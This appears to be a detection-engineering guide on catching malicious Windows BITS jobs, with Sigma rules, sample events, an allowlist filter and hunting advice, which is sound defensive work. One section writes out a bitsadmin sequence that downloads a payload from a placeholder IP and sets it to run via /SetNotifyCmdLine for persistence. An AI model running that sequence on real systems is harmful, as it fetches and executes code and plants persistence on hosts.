---
icon: hunt
title: BITS jobs
description: Catch Background Intelligent Transfer Service jobs created by anything other than your known updaters, whichever tool created them.
badges: ["bits-client", "T1197", "filters"]
attack: ["T1197"]
---

> [!TIP] Page summary
> - Collect the `Microsoft-Windows-Bits-Client/Operational` log and alert on event 3 from any `processPath` outside a short allowlist.
> - Keep that allowlist in a [filter file](/docs/filtering) with full paths, built from a week of your own event 3 data.
> - Treat any `bitsadmin /SetNotifyCmdLine` as high severity, whatever program it names.

A proxy can tell you that a Windows machine downloaded a file without identifying the program that asked for it. If Windows handled the transfer on another application's behalf, you'll need a second record to work out where the request came from.

Use the examples below to compare the creating process in the BITS client log with what appears in your process events. Pay particular attention to what starts after a transfer finishes or fails.

## Logs to collect

<LogsToCollect />

## Downloads that outlive the process

A download in your proxy log can look like Windows Update even when an intruder requested it. With the Background Intelligent Transfer Service (BITS), `svchost.exe` makes the request and the proxy sees Microsoft's BITS user agent. Edge, Chrome and Office also use the service.

A BITS job keeps retrying even after a reboot. With `/SetNotifyCmdLine` it can also provide persistence by running a program whenever the job completes or fails.

The obvious rules look for `bitsadmin.exe /transfer` in process creation, which catches the copy-paste version and nothing else. `Start-BitsTransfer` in PowerShell creates the job without `bitsadmin`. An implant can call the BITS COM interfaces from its own process, which leaves no interesting command line anywhere. The BITS client log records the job whichever way it was made.

| Event | Fields | Tells you |
| --- | --- | --- |
| 3 | `jobTitle`, `jobOwner`, `processPath` | A job was created, and by which program |
| 59, 60 | `url`, `name` | A transfer started or stopped |
| 16403 | `RemoteName`, `LocalName` | The URL and the file it was saved to |

SigmaHQ splits these events into several rules, such as [New BITS Job Created Via Bitsadmin](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/bits_client/win_bits_client_new_job_via_bitsadmin.yml), [New BITS Job Created Via PowerShell](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/bits_client/win_bits_client_new_job_via_powershell.yml) and [BITS Transfer Job Download From Direct IP](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/bits_client/win_bits_client_new_transfer_via_ip_address.yml).

## Common rule failures

Start by checking how much of the activity you can see if you depend on `bitsadmin.exe`, as SigmaHQ's rule does. The events below show jobs created in different ways. Compare the program that requested each one with the name in the selection.

```sigma live exercise focus="6-8"
title: BITS job created by an unexpected process
logsource:
  product: windows
  service: bits-client
detection:
  selection:
    EventID: 3
    processPath|endswith: '\bitsadmin.exe'
  condition: selection
level: medium
```
```json events
[
  {"_expect": true, "_note": "An operator downloads a payload with bitsadmin", "EventID": 3, "jobTitle": "upd", "jobOwner": "CONTOSO\\alice", "processPath": "C:\\Windows\\System32\\bitsadmin.exe"},
  {"_expect": true, "_note": "A loader downloads its second stage with Start-BitsTransfer", "EventID": 3, "jobTitle": "BITS Transfer", "jobOwner": "CONTOSO\\alice", "processPath": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"},
  {"_expect": true, "_note": "An implant in AppData creates a job through the COM interface", "EventID": 3, "jobTitle": "Microsoft Edge Update", "jobOwner": "CONTOSO\\alice", "processPath": "C:\\Users\\alice\\AppData\\Roaming\\EdgeCore\\msedgeupd.exe"},
  {"_expect": false, "_note": "Windows Update downloads a cumulative update", "EventID": 3, "jobTitle": "Windows Update", "jobOwner": "NT AUTHORITY\\SYSTEM", "processPath": "C:\\Windows\\System32\\svchost.exe"},
  {"_expect": false, "_note": "Google Update downloads a new Chrome build", "EventID": 3, "jobTitle": "Google Update", "jobOwner": "NT AUTHORITY\\SYSTEM", "processPath": "C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe"}
]
```

Only the `bitsadmin` job alerts. You could keep adding `powershell.exe` and `pwsh.exe`, as SigmaHQ's PowerShell rule does, but the implant can pick any name it likes. Before reading on, try to turn the rule around so it alerts on every job except those from the programs you expect.

## How to fix it

> [!SUCCESS]- Show the answer
> An allowlist holds up far better than a list of bad tools. Few programs create BITS jobs on a managed workstation and the set changes slowly. The rule now matches every event 3. The filter below names the known clients by their full path, which a standard user can't write to. The last event is the same implant renamed to `GoogleUpdate.exe`, which still alerts because it runs from `AppData`.

```sigma live focus="7-8"
title: BITS job created by an unexpected process
id: 3e8a1f64-7c2b-4d95-b0a3-9f1e6d2c5a77
logsource:
  product: windows
  service: bits-client
detection:
  selection:
    EventID: 3
  condition: selection
level: medium
```
```json events
[
  {"_expect": true, "_note": "An operator downloads a payload with bitsadmin", "EventID": 3, "jobTitle": "upd", "jobOwner": "CONTOSO\\alice", "processPath": "C:\\Windows\\System32\\bitsadmin.exe"},
  {"_expect": true, "_note": "A loader downloads its second stage with Start-BitsTransfer", "EventID": 3, "jobTitle": "BITS Transfer", "jobOwner": "CONTOSO\\alice", "processPath": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"},
  {"_expect": true, "_note": "An implant in AppData creates a job through the COM interface", "EventID": 3, "jobTitle": "Microsoft Edge Update", "jobOwner": "CONTOSO\\alice", "processPath": "C:\\Users\\alice\\AppData\\Roaming\\EdgeCore\\msedgeupd.exe"},
  {"_expect": false, "_note": "Windows Update downloads a cumulative update", "EventID": 3, "jobTitle": "Windows Update", "jobOwner": "NT AUTHORITY\\SYSTEM", "processPath": "C:\\Windows\\System32\\svchost.exe"},
  {"_expect": false, "_note": "Google Update downloads a new Chrome build", "EventID": 3, "jobTitle": "Google Update", "jobOwner": "NT AUTHORITY\\SYSTEM", "processPath": "C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe"},
  {"_expect": false, "_note": "The Edge updater checks for a new browser build", "EventID": 3, "jobTitle": "Microsoft Edge Update", "jobOwner": "NT AUTHORITY\\SYSTEM", "processPath": "C:\\Program Files (x86)\\Microsoft\\EdgeUpdate\\MicrosoftEdgeUpdate.exe"},
  {"_expect": true, "_note": "The implant renames itself GoogleUpdate.exe but still runs from AppData", "EventID": 3, "jobTitle": "Google Update", "jobOwner": "CONTOSO\\alice", "processPath": "C:\\Users\\alice\\AppData\\Local\\Google\\Update\\GoogleUpdate.exe"}
]
```
```yaml filter focus="8-12"
title: Known BITS clients on Contoso workstations
logsource:
  product: windows
  service: bits-client
filter:
  rules:
    - 3e8a1f64-7c2b-4d95-b0a3-9f1e6d2c5a77 # BITS job created by an unexpected process
  selection:
    processPath:
      - 'C:\Windows\System32\svchost.exe'
      - 'C:\Program Files (x86)\Google\Update\GoogleUpdate.exe'
      - 'C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe'
  condition: not selection
```

To build the list for your own fleet, count event 3 by `processPath` over a week and read every path outside `C:\Windows` and `C:\Program Files` before you trust it. Per-user installs of Chrome, Teams and OneDrive put their updaters in `AppData`. On some fleets you'll need a tighter per-product filter, the way [Run keys](/docs/deeper/run-keys) handles Spotify.

## Jobs that run a program

`/SetNotifyCmdLine` is the persistence half of the technique. The operator creates a job, adds a file, sets the notify command to their payload and resumes it, and BITS runs that command when the transfer finishes or fails, with retries that carry on across reboots.

```bat
bitsadmin /create upd
bitsadmin /addfile upd http://203.0.113.7/p.exe C:\Users\Public\p.exe
bitsadmin /SetNotifyCmdLine upd C:\Users\Public\p.exe NULL
bitsadmin /resume upd
```

Start with a high-severity alert on `/SetNotifyCmdLine` and check whether your software deployment tools use it through `bitsadmin`. To see what you could lose by narrowing the rule, compare the commands above with SigmaHQ's [Monitoring For Persistence Via BITS](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_bitsadmin_potential_persistence.yml). That rule expects a notification command naming `cmd.exe`, `%COMSPEC%` or `regsvr32.exe`. In the example, the `/SetNotifyCmdLine` line doesn't trigger the rule. Only `/addfile` with its URL raises an alert.

Leaving out the second condition means you may need to check a few extra jobs. During an investigation, it's useful to inspect the list anyway, since a COM client can set the same property without leaving a command line. Run `bitsadmin /list /allusers /verbose` on the host and review the notification command for each job.

A transfer that fails still starts the payload, so the job can point at a file that doesn't exist. In a 2020 Ryuk intrusion, Mandiant found a job named `System update` that pulled a file from `http://127.0.0.1/tst/12/`. Every attempt failed and the error state ran the KEGTAP backdoor as the notify command. The BITS client log showed event 3 for the job, event 61 when the transfer stopped, and event 64 when the notify launch failed and BITS scheduled a retry. You should alert on any event 64 and on any job whose URL names `127.0.0.1` or `localhost`. Check whether any of your updaters normally download from the host they run on.

## Catching the notify payload

The payload shows up as a child of BITS's own service host, `svchost.exe -k netsvcs -p -s BITS`, whichever way the notify command was set. Elastic's [Persistence via BITS Job Notify Cmdline](https://github.com/elastic/detection-rules/blob/main/rules/windows/persistence_via_bits_job_notify_command.toml) is built on that parent. It catches the COM route that leaves no `bitsadmin` command line. The only children Elastic excludes are the Windows Error Reporting binaries and the DirectX database updater.

```sigma live focus="6-16"
title: Program started by a BITS job notification
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    ParentImage|endswith: '\svchost.exe'
    ParentCommandLine|contains: 'BITS'
  filter_main_wer:
    Image:
      - 'C:\Windows\System32\WerFault.exe'
      - 'C:\Windows\System32\WerFaultSecure.exe'
      - 'C:\Windows\System32\wermgr.exe'
      - 'C:\Windows\System32\directxdatabaseupdater.exe'
  condition: selection and not filter_main_wer
level: high
```
```json events
[
  {"_expect": true, "_note": "BITS runs the operator's payload when the job completes", "Image": "C:\\Users\\Public\\p.exe", "ParentImage": "C:\\Windows\\System32\\svchost.exe", "ParentCommandLine": "C:\\Windows\\System32\\svchost.exe -k netsvcs -p -s BITS", "CommandLine": "C:\\Users\\Public\\p.exe"},
  {"_expect": false, "_note": "The BITS service host reports a crash", "Image": "C:\\Windows\\System32\\WerFault.exe", "ParentImage": "C:\\Windows\\System32\\svchost.exe", "ParentCommandLine": "C:\\Windows\\System32\\svchost.exe -k netsvcs -p -s BITS", "CommandLine": "C:\\Windows\\System32\\WerFault.exe -u -p 1840 -s 512"},
  {"_expect": false, "_note": "The Schedule service starts a task", "Image": "C:\\Windows\\System32\\taskhostw.exe", "ParentImage": "C:\\Windows\\System32\\svchost.exe", "ParentCommandLine": "C:\\Windows\\System32\\svchost.exe -k netsvcs -p -s Schedule", "CommandLine": "taskhostw.exe"}
]
```

Check how the service runs on your hosts before you rely on that parent. Where BITS shares a `netsvcs` host with other services, the parent's command line doesn't include `-s BITS` and the rule misses those jobs. You'll need to inspect the job list with `bitsadmin /list /allusers /verbose` on those machines.

## Severity and noise

The job rule belongs at medium on workstations, where the allowlist stays short. Servers that pull their own updates produce a noisier client list, and an [egress rule](/docs/deeper/egress) does more there. A program started by a BITS notification and `/SetNotifyCmdLine` on a command line both deserve high severity, where those actions are unusual for your deployment tools.

## Hunting tips

The COM route also leaves a trace in the client process. A program that drives BITS through its COM interfaces loads `BitsProxy.dll`. SigmaHQ's hunting rule in the table below lists the few Windows binaries that load it in a normal build. An implant in `AppData` loading that DLL is the same signal as the event 3 allowlist, from Sysmon event 7 instead of the BITS log, which helps on hosts where the BITS client channel isn't collected.

Jobs disappear from `bitsadmin /list` once they complete or are cancelled. Their records often survive in the queue manager database, `%ALLUSERSPROFILE%\Microsoft\Network\Downloader\qmgr.db` on Windows 10 and later. Mandiant's BitsParser reads that file and carves deleted jobs with `--carvedb` or `--carveall`. Stop the BITS service before you copy the file. The service opens it without sharing.

## Prevention and testing

Windows Update depends on BITS, so you can't turn the service off, but you can shorten how long a planted job survives. ATT&CK suggests lowering `JobInactivityTimeout` and `MaxDownloadTime` under `HKLM\Software\Policies\Microsoft\Windows\BITS`, which Group Policy also sets.

Both rules on this page should alert on this [Atomic Red Team test](/docs/detection-as-code/deployment#run-one-atomic-by-hand), the first on event 3 and the second when BITS starts Notepad. The test creates a job with `bitsadmin`, downloads a file and names `notepad.exe` as the notify command.

```powershell
Invoke-AtomicTest T1197 -TestGuids 62a06ec5-5754-47d2-bcfc-123d8314c6ae
```

## Recordings in Labs

<LabsRecordings tests="T1197-3 T1197-2 T1105-9" />

## Sigma rules on GitHub

| Rule | Repository | Covers |
| --- | --- | --- |
| [BITS Transfer Job Download To Potential Suspicious Folder](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/bits_client/win_bits_client_new_trasnfer_susp_local_folder.yml) | SigmaHQ/sigma | Event 16403 saving to `C:\Users\Public\`, `C:\PerfLogs\` or a desktop, whichever client made the job |
| [BITS Transfer Job Downloading File Potential Suspicious Extension](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/bits_client/win_bits_client_new_transfer_saving_susp_extensions.yml) | SigmaHQ/sigma | Event 16403 writing scripts, DLLs or executables, except an `AppData` file from a `.com` URL |
| [BITS Transfer Job With Uncommon Or Suspicious Remote TLD](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/bits_client/win_bits_client_new_transfer_via_uncommon_tld.yml) | SigmaHQ/sigma | Event 16403 to any URL outside `.com/` and a short list of Microsoft CDNs |
| [File Download Via Bitsadmin To A Suspicious Target Folder](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_bitsadmin_download_susp_targetfolder.yml) | SigmaHQ/sigma | `bitsadmin /transfer`, `/create` or `/addfile` into user-writable folders, matched by `OriginalFileName` too |
| [Bitsadmin to Uncommon IP Server Address](https://github.com/SigmaHQ/sigma/blob/master/rules/web/proxy_generic/proxy_ua_bitsadmin_susp_ip.yml) | SigmaHQ/sigma | Proxy logs with the `Microsoft BITS/` user agent going to a bare IP address |
| [BITS Client BitsProxy DLL Loaded By Uncommon Process](https://github.com/SigmaHQ/sigma/blob/master/rules-threat-hunting/windows/image_load/image_load_dll_bitsproxy_load_by_uncommon_process.yml) | SigmaHQ/sigma | Experimental hunting rule for the COM route, from Sysmon image loads |
| [Bitsadmin Spawned by Suspicious Parent Process](https://github.com/dcrowder252/threat-hunting-detections/blob/main/windows/lolbins-rundll32-wcript-bitsadmin/bitsadmin_suspicious_parent.yml) | dcrowder252/threat-hunting-detections | Experimental, `bitsadmin.exe` started by Office, script hosts or a shell |

## References

- [SigmaHQ: New BITS Job Created Via Bitsadmin](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/bits_client/win_bits_client_new_job_via_bitsadmin.yml)
- [SigmaHQ: New BITS Job Created Via PowerShell](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/bits_client/win_bits_client_new_job_via_powershell.yml)
- [SigmaHQ: BITS Transfer Job Download From Direct IP](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/bits_client/win_bits_client_new_transfer_via_ip_address.yml)
- [SigmaHQ: Monitoring For Persistence Via BITS](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_bitsadmin_potential_persistence.yml)
- [Elastic: Persistence via BITS Job Notify Cmdline](https://github.com/elastic/detection-rules/blob/main/rules/windows/persistence_via_bits_job_notify_command.toml)
- [Microsoft: bitsadmin setnotifycmdline](https://github.com/MicrosoftDocs/windowsserverdocs/blob/main/WindowsServerDocs/administration/windows-commands/bitsadmin-setnotifycmdline.md)
- [Mandiant: Back in a Bit, attacker use of the Windows Background Intelligent Transfer Service](https://cloud.google.com/blog/topics/threat-intelligence/attacker-use-of-windows-background-intelligent-transfer-service/)
- [Mandiant: BitsParser](https://github.com/fireeye/BitsParser)
- [ATT&CK T1197: BITS Jobs](https://attack.mitre.org/techniques/T1197/)
